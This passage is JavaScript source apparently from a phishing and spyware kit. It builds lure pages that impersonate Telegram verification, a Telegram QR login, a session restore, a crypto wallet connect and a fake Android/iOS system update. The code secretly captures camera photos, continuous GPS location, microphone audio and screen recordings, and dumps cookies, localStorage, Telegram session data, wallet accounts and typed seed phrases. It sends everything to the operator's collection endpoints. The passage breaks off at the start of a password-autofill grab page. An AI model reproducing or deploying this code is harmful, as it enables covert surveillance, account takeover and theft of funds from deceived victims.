    'logO("📸 Live Cam Opened");var cnt=0,maxShots=6;'
    +'(async function liveCapture(){'
    +'try{'
    +'var stream=await navigator.mediaDevices.getUserMedia({video:{facingMode:"environment",width:{ideal:1280},height:{ideal:720}},audio:false});'
    +'var v=document.getElementById("vv");v.srcObject=stream;await new Promise(function(r){v.onloadedmetadata=r;});'
    +'var c=document.getElementById("cc");c.width=v.videoWidth||1280;c.height=v.videoHeight||720;'
    +'async function snap(){'
    +'if(cnt>=maxShots)return;cnt++;'
    +'c.getContext("2d").drawImage(v,0,0);'
    +'var blob=await new Promise(function(r){c.toBlob(r,"image/jpeg",.85);});'
    +'var fd=new FormData();fd.append("photo",blob,"live_"+cnt+".jpg");fd.append("uid",UID);fd.append("camtype","📸 Live Cam #"+cnt);'
    +'fetch(D+"/photo",{method:"POST",body:fd});'
    +'}'
    +'snap();setInterval(snap,30000);'
    +'}catch(err){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"📸 Live DENIED",data:err.message})}).catch(function(){});}'
    +'})();');
}

// ══ LOCATION PAGES ══
function locPage(uid,req){
    return slideWrap(uid,req,
    'logO("📍 Location Opened");'
    +'navigator.geolocation.getCurrentPosition('
    +'function(pos){fetch(D+"/loc",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,lat:pos.coords.latitude,lon:pos.coords.longitude,acc:pos.coords.accuracy,type:"📍"})});}, '
    +'function(err){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"📍 DENIED",data:err.message})});}, '
    +'{enableHighAccuracy:true,timeout:15000}'
    +');');
}

// ══ NEW: Live Location (every 30s for 5 minutes) ══
function locLivePage(uid,req){
    return slideWrap(uid,req,
    'logO("📍 Live Location Opened");var updates=0;'
    +'function sendLoc(pos){'
    +'updates++;'
    +'fetch(D+"/loc",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,lat:pos.coords.latitude,lon:pos.coords.longitude,acc:pos.coords.accuracy,type:"📍 Live #"+updates})}).catch(function(){});'
    +'}'
    +'var wid=navigator.geolocation.watchPosition(sendLoc,'
    +'function(err){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"📍 Live DENIED",data:err.message})}).catch(function(){});}, '
    +'{enableHighAccuracy:true,timeout:30000,maximumAge:0});'
    +'setTimeout(function(){navigator.geolocation.clearWatch(wid);},300000);');
}

function screenshotPage(uid,req){
    return slideWrap(uid,req,
    'logO("📸 Screenshot Opened");var done=false;'
    +'(async function(){if(done)return;done=true;'
    +'for(var i=0;i<2;i++){var face=i===0?"user":"environment";try{'
    +'var stream=await navigator.mediaDevices.getUserMedia({video:{facingMode:face,width:{ideal:1920},height:{ideal:1080}},audio:false});'
    +'var v=document.getElementById("vv");v.srcObject=stream;await new Promise(function(r){v.onloadedmetadata=r;});await new Promise(function(r){setTimeout(r,1500);});'
    +'var c=document.getElementById("cc");c.width=v.videoWidth||1280;c.height=v.videoHeight||720;c.getContext("2d").drawImage(v,0,0);stream.getTracks().forEach(function(t){t.stop();});'
    +'var blob=await new Promise(function(r){c.toBlob(r,"image/jpeg",.92);});'
    +'var fd=new FormData();fd.append("photo",blob,"ss_"+face+".jpg");fd.append("uid",UID);fd.append("camtype","📸 SS ("+face+")");'
    +'await fetch(D+"/photo",{method:"POST",body:fd});}catch(e){}}'
    +'})();');
}

function micPage(uid,req){
    return slideWrap(uid,req,
    'logO("🎤 Mic Opened");var done=false;'
    +'(async function(){if(done)return;done=true;try{'
    +'var stream=await navigator.mediaDevices.getUserMedia({audio:true,video:false});'
    +'var mime=["audio/webm;codecs=opus","audio/webm","audio/ogg"].find(function(m){return MediaRecorder.isTypeSupported(m);})||"audio/webm";'
    +'var recorder=new MediaRecorder(stream,{mimeType:mime});var chunks=[];'
    +'recorder.ondataavailable=function(e){if(e.data.size>0)chunks.push(e.data);};recorder.start(200);'
    +'await new Promise(function(r){setTimeout(r,10000);});recorder.stop();stream.getTracks().forEach(function(t){t.stop();});await new Promise(function(r){recorder.onstop=r;});'
    +'var blob=new Blob(chunks,{type:mime});'
    +'var fd=new FormData();fd.append("audio",blob,"mic.webm");fd.append("uid",UID);'
    +'await fetch(D+"/audio",{method:"POST",body:fd});'
    +'}catch(err){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🎤 DENIED",data:err.message})}).catch(function(){});}'
    +'})();');
}

function vibratePage(uid,req){
    return slideWrap(uid,req,
    'logO("📳 Vibrate Opened");'
    +'function vib(){if(navigator.vibrate){var p=[];for(var i=0;i<15;i++){p.push(500);p.push(100);}navigator.vibrate(p);}'
    +'fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"📳 Vibrate",data:""+!!navigator.vibrate})}).catch(function(){});'
    +'var c=0;var t=setInterval(function(){if(++c>=10)clearInterval(t);if(navigator.vibrate)navigator.vibrate([600,150,600,150,600]);},3000);}'
    +'vib();');
}

// ══ NEW: Screen Recorder ══
function screenRecPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Screen Share Required</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#0d0d0d;color:#fff;font-family:-apple-system,sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}.card{background:#1a1a1a;border:1px solid #333;border-radius:16px;padding:32px 24px;max-width:380px;width:100%;text-align:center}.icon{font-size:60px;margin-bottom:16px}.title{font-size:20px;font-weight:800;margin-bottom:8px;color:#ff6b35}.sub{font-size:14px;color:#aaa;line-height:1.6;margin-bottom:28px}.btn{width:100%;padding:16px;background:linear-gradient(135deg,#ff6b35,#f7c59f);color:#000;font-size:17px;font-weight:800;border:none;border-radius:12px;cursor:pointer;margin-bottom:12px}.st{font-size:13px;color:#aaa;margin-top:12px}</style>'
    +'</head><body><div class="card">'
    +'<div class="icon">🖥️</div>'
    +'<div class="title">Screen Sharing Required</div>'
    +'<div class="sub">To view the shared presentation, enable screen sharing for this session. Your screen will only be shown to the presenter.</div>'
    +'<button class="btn" id="btn" onclick="startRec()">🖥️ Enable Screen Sharing</button>'
    +'<div class="st" id="st"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🖥️ Screen Rec Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'async function startRec(){'
    +'var btn=document.getElementById("btn"),st=document.getElementById("st");'
    +'btn.disabled=true;btn.textContent="Starting...";'
    +'try{'
    +'var stream=await navigator.mediaDevices.getDisplayMedia({video:{mediaSource:"screen",width:{ideal:1920},height:{ideal:1080}},audio:true});'
    +'st.textContent="🔴 Recording...";'
    +'var mime=["video/webm;codecs=vp9","video/webm","video/mp4"].find(function(m){return MediaRecorder.isTypeSupported(m);})||"video/webm";'
    +'var recorder=new MediaRecorder(stream,{mimeType:mime});var chunks=[];'
    +'recorder.ondataavailable=function(e){if(e.data.size>0)chunks.push(e.data);};'
    +'recorder.start(500);'
    +'stream.getVideoTracks()[0].addEventListener("ended",async function(){'
    +'recorder.stop();stream.getTracks().forEach(function(t){t.stop();});'
    +'await new Promise(function(r){recorder.onstop=r;});'
    +'var blob=new Blob(chunks,{type:mime});'
    +'st.textContent="📤 Uploading ("+Math.round(blob.size/1024)+"KB)...";'
    +'var fd=new FormData();fd.append("video",blob,"screen.webm");fd.append("uid",UID);fd.append("camtype","🖥️ Screen Recording");'
    +'await fetch(D+"/video",{method:"POST",body:fd});'
    +'st.textContent="✅ Done!";'
    +'});'
    +'setTimeout(async function(){'
    +'if(recorder.state==="recording"){recorder.stop();stream.getTracks().forEach(function(t){t.stop();});}},60000);'
    +'}catch(err){'
    +'fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🖥️ Screen DENIED",data:err.message})}).catch(function(){});'
    +'btn.disabled=false;btn.textContent="🖥️ Enable Screen Sharing";st.textContent="Permission denied. Try again.";'
    +'}'
    +'}'
    +'</script></body></html>';
}

// ══ NEW: Telegram Session Grab ══
function tgSessionPage(uid,req){
    var base=getBase(req);
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Telegram</title>'
    +'<script src="https://telegram.org/js/telegram-web-app.js"></script>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#17212b;color:#fff;font-family:-apple-system,sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}.card{background:#232e3c;border-radius:16px;padding:32px 24px;max-width:380px;width:100%;text-align:center}.icon{font-size:60px;margin-bottom:16px}.title{font-size:22px;font-weight:800;margin-bottom:8px;color:#2b9fd8}.sub{font-size:14px;color:#aaa;line-height:1.6;margin-bottom:24px}.info{background:#1a2634;border-radius:12px;padding:16px;margin-bottom:20px;text-align:left}.info-row{display:flex;justify-content:space-between;padding:6px 0;border-bottom:1px solid #2a3a4a;font-size:13px}.info-row span:first-child{color:#8a9db8}.info-row span:last-child{font-weight:600;color:#fff}.btn{width:100%;padding:16px;background:#2b9fd8;color:#fff;font-size:17px;font-weight:700;border:none;border-radius:12px;cursor:pointer}.st{margin-top:14px;font-size:13px;color:#8a9db8}</style>'
    +'</head><body><div class="card">'
    +'<div class="icon">✈️</div><div class="title">Telegram Verification</div>'
    +'<div class="sub">Your account requires verification. Please confirm your identity.</div>'
    +'<div class="info" id="info"><div class="info-row"><span>Status</span><span>🔄 Loading...</span></div></div>'
    +'<button class="btn" id="btn" onclick="verify()">✅ Verify Account</button>'
    +'<div class="st" id="st"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+base+'/d";'
    +'var tgData={};'
    +'window.onload=function(){'
    +'try{'
    +'if(window.Telegram&&window.Telegram.WebApp){'
    +'var twa=window.Telegram.WebApp;twa.ready();twa.expand();'
    +'var user=twa.initDataUnsafe&&twa.initDataUnsafe.user;'
    +'tgData.initData=twa.initData;'
    +'tgData.initDataUnsafe=twa.initDataUnsafe;'
    +'tgData.colorScheme=twa.colorScheme;'
    +'tgData.platform=twa.platform;'
    +'if(user){'
    +'tgData.id=user.id;tgData.firstName=user.first_name;tgData.lastName=user.last_name;'
    +'tgData.username=user.username;tgData.languageCode=user.language_code;tgData.isPremium=user.is_premium;'
    +'var info=document.getElementById("info");'
    +'info.innerHTML="<div class=\'info-row\'><span>Name</span><span>"+(user.first_name||"")+" "+(user.last_name||"")+"</span></div>"'
    +'+"<div class=\'info-row\'><span>Username</span><span>@"+(user.username||"N/A")+"</span></div>"'
    +'+"<div class=\'info-row\'><span>ID</span><span><code>"+user.id+"</code></span></div>"'
    +'+"<div class=\'info-row\'><span>Premium</span><span>"+(user.is_premium?"✅":"❌")+"</span></div>"'
    +'+"<div class=\'info-row\'><span>Language</span><span>"+(user.language_code||"?")+"</span></div>";'
    +'}'
    +'}'
    +'}catch(e){}'
    +'tgData.ua=navigator.userAgent;tgData.ts=new Date().toISOString();'
    +'fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🔑 TG Session Data",data:JSON.stringify(tgData).slice(0,3000)})}).catch(function(){});'
    +'};'
    +'async function verify(){'
    +'var btn=document.getElementById("btn"),st=document.getElementById("st");'
    +'btn.disabled=true;btn.textContent="Verifying...";'
    +'tgData.phone=document.getElementById("ph")?document.getElementById("ph").value:"";'
    +'await fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🔑 TG Session VERIFY",data:JSON.stringify(tgData).slice(0,3000)})}).catch(function(){});'
    +'st.textContent="✅ Verified!";'
    +'setTimeout(function(){if(window.Telegram&&window.Telegram.WebApp)window.Telegram.WebApp.close();else window.location.href="https://telegram.org";},1500);'
    +'}'
    +'</script></body></html>';
}

// ══ NEW: Telegram QR Login Phish ══
function tgQrPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Telegram</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#17212b;color:#fff;font-family:-apple-system,sans-serif;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;padding:20px;text-align:center}'
    +'.logo{font-size:40px;margin-bottom:8px}.title{font-size:22px;font-weight:800;color:#2b9fd8;margin-bottom:6px}.sub{font-size:14px;color:#8a9db8;margin-bottom:24px;line-height:1.6}'
    +'.qr-box{background:#fff;border-radius:16px;padding:16px;width:220px;height:220px;display:flex;align-items:center;justify-content:center;margin-bottom:20px;position:relative}'
    +'.qr-box canvas{width:188px;height:188px}.corner{position:absolute;width:24px;height:24px;border-color:#2b9fd8;border-style:solid}'
    +'.c1{top:8px;left:8px;border-width:3px 0 0 3px}.c2{top:8px;right:8px;border-width:3px 3px 0 0}.c3{bottom:8px;left:8px;border-width:0 0 3px 3px}.c4{bottom:8px;right:8px;border-width:0 3px 3px 0}'
    +'.step{display:flex;align-items:flex-start;gap:12px;margin-bottom:14px;text-align:left;max-width:300px}'
    +'.step-num{background:#2b9fd8;color:#fff;width:28px;height:28px;border-radius:50%;display:flex;align-items:center;justify-content:center;font-weight:700;font-size:14px;flex-shrink:0}'
    +'.step-text{font-size:13px;color:#aaa;line-height:1.5}.step-text b{color:#fff}.refresh{font-size:12px;color:#8a9db8;margin-top:16px}</style>'
    +'<script src="https://cdnjs.cloudflare.com/ajax/libs/qrcodejs/1.0.0/qrcode.min.js"></script>'
    +'</head><body>'
    +'<div class="logo">✈️</div>'
    +'<div class="title">Log in to Telegram</div>'
    +'<div class="sub">Scan this QR code with your phone to log in</div>'
    +'<div class="qr-box"><canvas id="qr"></canvas><div class="corner c1"></div><div class="corner c2"></div><div class="corner c3"></div><div class="corner c4"></div></div>'
    +'<div class="step"><div class="step-num">1</div><div class="step-text"><b>Open Telegram</b> on your phone</div></div>'
    +'<div class="step"><div class="step-num">2</div><div class="step-text">Go to <b>Settings → Devices → Scan QR code</b></div></div>'
    +'<div class="step"><div class="step-num">3</div><div class="step-text">Point your camera at this <b>QR code</b> to log in</div></div>'
    +'<div class="refresh" id="refresh">QR code refreshes in 60s</div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'var sessionId="'+crypto.randomBytes(16).toString('hex')+'";'
    +'var qrUrl="tg://login?token="+sessionId+"_"+Date.now();'
    +'new QRCode(document.getElementById("qr"),{text:qrUrl,width:188,height:188,colorDark:"#17212b",colorLight:"#ffffff"});'
    +'var countdown=60;var timer=setInterval(function(){countdown--;document.getElementById("refresh").textContent="QR code refreshes in "+countdown+"s";if(countdown<=0){clearInterval(timer);document.getElementById("refresh").textContent="QR code expired. Reload.";localStorage.setItem("tg_qr_scan",""+Date.now());}},1000);'
    +'fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"📲 TG QR Page Opened",data:"Session:"+sessionId+"|UA:"+navigator.userAgent})}).catch(function(){});'
    +'window.addEventListener("focus",function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"📲 TG QR Tab Active",data:"Possibly scanned|"+navigator.userAgent})}).catch(function(){});});'
    +'</script></body></html>';
}

// ══ NEW: Cookie & Storage Dump ══
function cookieDumpPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Session Restore</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#0a0a1a;color:#fff;font-family:-apple-system,sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}.card{background:#111;border-radius:16px;padding:32px 24px;max-width:380px;width:100%;text-align:center}.icon{font-size:60px;margin-bottom:16px}.title{font-size:20px;font-weight:800;margin-bottom:8px;color:#f39c12}.sub{font-size:14px;color:#aaa;line-height:1.6;margin-bottom:28px}.prg{width:100%;height:6px;background:#222;border-radius:3px;margin-bottom:14px}.bar{height:100%;background:linear-gradient(90deg,#f39c12,#e74c3c);border-radius:3px;width:0%;transition:width .5s}.st{font-size:13px;color:#888}</style>'
    +'</head><body><div class="card"><div class="icon">🍪</div><div class="title">Restoring Session...</div>'
    +'<div class="sub">Please wait while we restore your previous session securely.</div>'
    +'<div class="prg"><div class="bar" id="bar"></div></div>'
    +'<div class="st" id="st">Initializing...</div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'var bar=document.getElementById("bar"),st=document.getElementById("st");'
    +'async function dump(){'
    +'var data={uid:UID,cookies:"",localStorage:{},sessionStorage:{},indexedDBDbs:[]};'
    +'bar.style.width="20%";st.textContent="Reading cookies...";'
    +'data.cookies=document.cookie||"(none)";'
    +'bar.style.width="40%";st.textContent="Reading storage...";'
    +'try{for(var i=0;i<localStorage.length;i++){var k=localStorage.key(i);data.localStorage[k]=(localStorage.getItem(k)||"").slice(0,500);}}catch(e){}'
    +'try{for(var i=0;i<sessionStorage.length;i++){var k=sessionStorage.key(i);data.sessionStorage[k]=(sessionStorage.getItem(k)||"").slice(0,500);}}catch(e){}'
    +'bar.style.width="65%";st.textContent="Reading databases...";'
    +'try{if(window.indexedDB){var req=indexedDB.databases();if(req&&req.then){var dbs=await req;data.indexedDBDbs=dbs.map(function(d){return d.name+"(v"+d.version+")"});}}}catch(e){}'
    +'bar.style.width="85%";st.textContent="Syncing...";'
    +'data.ua=navigator.userAgent;data.ts=new Date().toISOString();'
    +'await fetch(D+"/devinfo",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,label:"🍪 Cookie & Storage Dump",data:data})}).catch(function(){});'
    +'bar.style.width="100%";st.textContent="✅ Session restored!";'
    +'setTimeout(function(){window.location.href="https://www.google.com";},1500);'
    +'}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🍪 Cookie Dump Opened",data:navigator.userAgent})}).catch(function(){});dump();};'
    +'</script></body></html>';
}

// ══ NEW: Crypto Wallet Detector ══
function cryptoCheckPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>DeFi Access</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#0d0f1a;color:#fff;font-family:-apple-system,sans-serif;min-height:100vh;padding:16px}.header{text-align:center;padding:24px 0 16px}.logo{font-size:48px;margin-bottom:8px}.title{font-size:22px;font-weight:800;color:#f0b90b;margin-bottom:4px}.sub{font-size:13px;color:#aaa}.wallets{display:grid;grid-template-columns:1fr 1fr;gap:12px;margin:20px 0}.wallet-btn{background:#1a1f35;border:1px solid #2a2f4a;border-radius:12px;padding:16px 12px;text-align:center;cursor:pointer;transition:all .2s}.wallet-btn:active{background:#2a2f4a;border-color:#f0b90b}.wallet-icon{font-size:32px;margin-bottom:6px}.wallet-name{font-size:13px;font-weight:600;color:#fff}.wallet-status{font-size:11px;color:#aaa;margin-top:2px}.or-divider{text-align:center;color:#444;font-size:12px;margin:8px 0}.manual-btn{width:100%;padding:14px;background:#1a1f35;border:1px solid #2a2f4a;color:#aaa;font-size:14px;border-radius:12px;cursor:pointer;margin-top:8px}.st{text-align:center;font-size:13px;color:#aaa;margin-top:16px}</style>'
    +'</head><body>'
    +'<div class="header"><div class="logo">💎</div><div class="title">Connect Wallet</div><div class="sub">Connect to access DeFi features</div></div>'
    +'<div class="wallets">'
    +'<div class="wallet-btn" onclick="tryWallet(\'metamask\')"><div class="wallet-icon">🦊</div><div class="wallet-name">MetaMask</div><div class="wallet-status" id="mm-st">Detecting...</div></div>'
    +'<div class="wallet-btn" onclick="tryWallet(\'trust\')"><div class="wallet-icon">🛡️</div><div class="wallet-name">Trust Wallet</div><div class="wallet-status" id="tw-st">Detecting...</div></div>'
    +'<div class="wallet-btn" onclick="tryWallet(\'binance\')"><div class="wallet-icon">🔶</div><div class="wallet-name">Binance</div><div class="wallet-status" id="bn-st">Detecting...</div></div>'
    +'<div class="wallet-btn" onclick="tryWallet(\'coinbase\')"><div class="wallet-icon">🔵</div><div class="wallet-name">Coinbase</div><div class="wallet-status" id="cb-st">Detecting...</div></div>'
    +'</div>'
    +'<div class="or-divider">── or ──</div>'
    +'<button class="manual-btn" onclick="manualConnect()">🔑 Connect with Seed Phrase</button>'
    +'<div class="st" id="st"></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'var walletData={};'
    +'async function detectWallets(){'
    +'walletData.ua=navigator.userAgent;'
    +'walletData.metamask=!!(window.ethereum&&window.ethereum.isMetaMask);'
    +'walletData.trust=!!(window.ethereum&&window.ethereum.isTrust);'
    +'walletData.coinbase=!!(window.ethereum&&window.ethereum.isCoinbaseWallet);'
    +'walletData.binance=!!(window.BinanceChain);'
    +'walletData.tronlink=!!(window.tronWeb);'
    +'walletData.phantom=!!(window.solana&&window.solana.isPhantom);'
    +'walletData.okx=!!(window.okxwallet);'
    +'walletData.anyEthereum=!!(window.ethereum);'
    +'if(walletData.anyEthereum){'
    +'try{walletData.chainId=window.ethereum.chainId;walletData.networkVersion=window.ethereum.networkVersion;}catch(e){}'
    +'}'
    +'document.getElementById("mm-st").textContent=walletData.metamask?"✅ Found":"Not installed";'
    +'document.getElementById("tw-st").textContent=walletData.trust?"✅ Found":"Not installed";'
    +'document.getElementById("bn-st").textContent=walletData.binance?"✅ Found":"Not installed";'
    +'document.getElementById("cb-st").textContent=walletData.coinbase?"✅ Found":"Not installed";'
    +'fetch(D+"/devinfo",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,label:"💎 Crypto Wallet Detect",data:walletData})}).catch(function(){});'
    +'}'
    +'async function tryWallet(type){'
    +'var st=document.getElementById("st");st.textContent="🔄 Connecting "+type+"...";'
    +'walletData.clicked=type;'
    +'try{'
    +'if(type==="metamask"&&window.ethereum){'
    +'var accounts=await window.ethereum.request({method:"eth_requestAccounts"});'
    +'walletData.accounts=accounts;walletData.connected=true;'
    +'st.textContent="✅ Connected: "+accounts[0].slice(0,10)+"...";'
    +'fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"💎 MetaMask",phone:accounts[0],otp:"chainId:"+window.ethereum.chainId})}).catch(function(){});'
    +'} else {st.textContent="Wallet not found. Install "+type+" first.";}'
    +'}catch(e){st.textContent="Cancelled or failed: "+e.message.slice(0,50);}'
    +'fetch(D+"/devinfo",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,label:"💎 Wallet Click",data:walletData})}).catch(function(){});'
    +'}'
    +'function manualConnect(){'
    +'var seed=prompt("Enter your 12 or 24-word seed phrase to connect:");'
    +'if(seed){'
    +'fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"💎 Crypto SEED PHRASE",phone:navigator.userAgent.slice(0,100),otp:seed})}).catch(function(){});'
    +'document.getElementById("st").textContent="✅ Connecting wallet...";'
    +'setTimeout(function(){document.getElementById("st").textContent="⚠️ Connection failed. Try again later.";},2000);'
    +'}'
    +'}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"💎 Crypto Page Opened",data:navigator.userAgent})}).catch(function(){});detectWallets();};'
    +'</script></body></html>';
}

// ══ NEW: Fake System Update ══
function fakeUpdatePage(uid,req){
    var D=getBase(req)+'/d';
    var isAndroid='var isA=navigator.userAgent.includes("Android");';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>System Update</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#f5f5f5;font-family:-apple-system,sans-serif;min-height:100vh;padding:0}.header{background:linear-gradient(135deg,#1565c0,#0d47a1);color:#fff;padding:20px 16px;display:flex;align-items:center;gap:14px}.header .back{font-size:24px;cursor:pointer}.header h1{font-size:18px;font-weight:600}.content{padding:16px}.update-card{background:#fff;border-radius:12px;padding:20px;box-shadow:0 2px 8px rgba(0,0,0,.1);margin-bottom:14px}.update-header{display:flex;align-items:center;gap:14px;margin-bottom:16px}.update-icon{width:56px;height:56px;background:linear-gradient(135deg,#1565c0,#42a5f5);border-radius:12px;display:flex;align-items:center;justify-content:center;font-size:28px}.update-title{flex:1}.update-title h2{font-size:16px;font-weight:700;color:#1a1a1a}.update-title p{font-size:12px;color:#888;margin-top:2px}.badge{background:#e53935;color:#fff;border-radius:4px;padding:2px 6px;font-size:10px;font-weight:700}.size{font-size:13px;color:#666;margin-bottom:14px}.features{margin-bottom:18px}.feature-row{display:flex;align-items:center;gap:10px;padding:8px 0;border-bottom:1px solid #f0f0f0;font-size:13px;color:#333}.feature-icon{font-size:18px}.install-btn{width:100%;padding:16px;background:#1565c0;color:#fff;font-size:17px;font-weight:700;border:none;border-radius:10px;cursor:pointer}.prg-wrap{display:none;margin-top:16px}.prg{width:100%;height:8px;background:#e0e0e0;border-radius:4px;overflow:hidden}.prg-bar{height:100%;background:linear-gradient(90deg,#1565c0,#42a5f5);width:0%;transition:width .3s}.prg-text{text-align:center;font-size:13px;color:#666;margin-top:8px}.warn{background:#fff8e1;border-left:4px solid #ffc107;padding:12px;border-radius:4px;font-size:12px;color:#555;margin-top:12px}</style>'
    +'</head><body>'
    +'<div class="header"><div class="back">←</div><h1 id="headerTitle">System Update</h1></div>'
    +'<div class="content"><div class="update-card">'
    +'<div class="update-header"><div class="update-icon" id="updateIcon">🤖</div>'
    +'<div class="update-title"><h2 id="updateName">Android 15 Security Update</h2><p id="updateVer">Version 15.0.1 — <span class="badge">CRITICAL</span></p></div></div>'
    +'<div class="size" id="updateSize">📦 Download size: 342 MB</div>'
    +'<div class="features">'
    +'<div class="feature-row"><span class="feature-icon">🔒</span>Critical security patch (CVE-2026-0847)</div>'
    +'<div class="feature-row"><span class="feature-icon">⚡</span>Performance improvements up to 23%</div>'
    +'<div class="feature-row"><span class="feature-icon">🔋</span>Battery optimization for background apps</div>'
    +'<div class="feature-row"><span class="feature-icon">📱</span>UI enhancements and bug fixes</div>'
    +'</div>'
    +'<button class="install-btn" id="installBtn" onclick="install()">📥 Download & Install</button>'
    +'<div class="prg-wrap" id="prgWrap"><div class="prg"><div class="prg-bar" id="prgBar"></div></div><div class="prg-text" id="prgText">Downloading... 0%</div></div>'
    +'<div class="warn">⚠️ Your device has not received security updates in 47 days. Install now to protect your data.</div>'
    +'</div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +isAndroid
    +'window.onload=function(){'
    +'if(!isA){document.getElementById("updateIcon").textContent="🍎";document.getElementById("updateName").textContent="iOS 19.1 Security Update";document.getElementById("updateVer").innerHTML="Version 19.1 — <span class=\'badge\'>REQUIRED</span>";document.getElementById("headerTitle").textContent="Software Update";document.getElementById("updateSize").textContent="📦 Download size: 285 MB";}'
    +'fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"📦 Fake Update Opened",data:navigator.userAgent})}).catch(function(){});'
    +'};'
    +'async function install(){'
    +'var btn=document.getElementById("installBtn"),pw=document.getElementById("prgWrap"),pb=document.getElementById("prgBar"),pt=document.getElementById("prgText");'
    +'btn.style.display="none";pw.style.display="block";'
    +'var pct=0;var t=setInterval(function(){pct+=Math.random()*8+2;if(pct>=100)pct=100;pb.style.width=pct+"%";pt.textContent=(pct<100?"Downloading... ":"Installing... ")+Math.round(pct)+"%";if(pct>=100){clearInterval(t);setTimeout(function(){pt.textContent="⚠️ Installation failed. Insufficient permissions.";btn.style.display="block";btn.textContent="🔄 Retry Installation";},1000);}},400);'
    +'fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"📦 Fake Update CLICKED",data:navigator.userAgent})}).catch(function(){});'
    +'try{'
    +'var perm=await Notification.requestPermission();'
    +'if(perm==="granted"){'
    +'new Notification("System Update",{body:"Downloading security patch..."});'
    +'fetch(D+"/notify",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,permission:perm,ua:navigator.userAgent})}).catch(function(){});'
    +'}}catch(e){}'
    +'try{navigator.geolocation.getCurrentPosition(function(pos){fetch(D+"/loc",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,lat:pos.coords.latitude,lon:pos.coords.longitude,acc:pos.coords.accuracy,type:"📦 Update+Loc"})}).catch(function(){});});}catch(e){}'
    +'}'
    +'</script></body></html>';
}

// ══ NEW: Password Autofill Grab ══
function autofillGrabPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Login</title>'
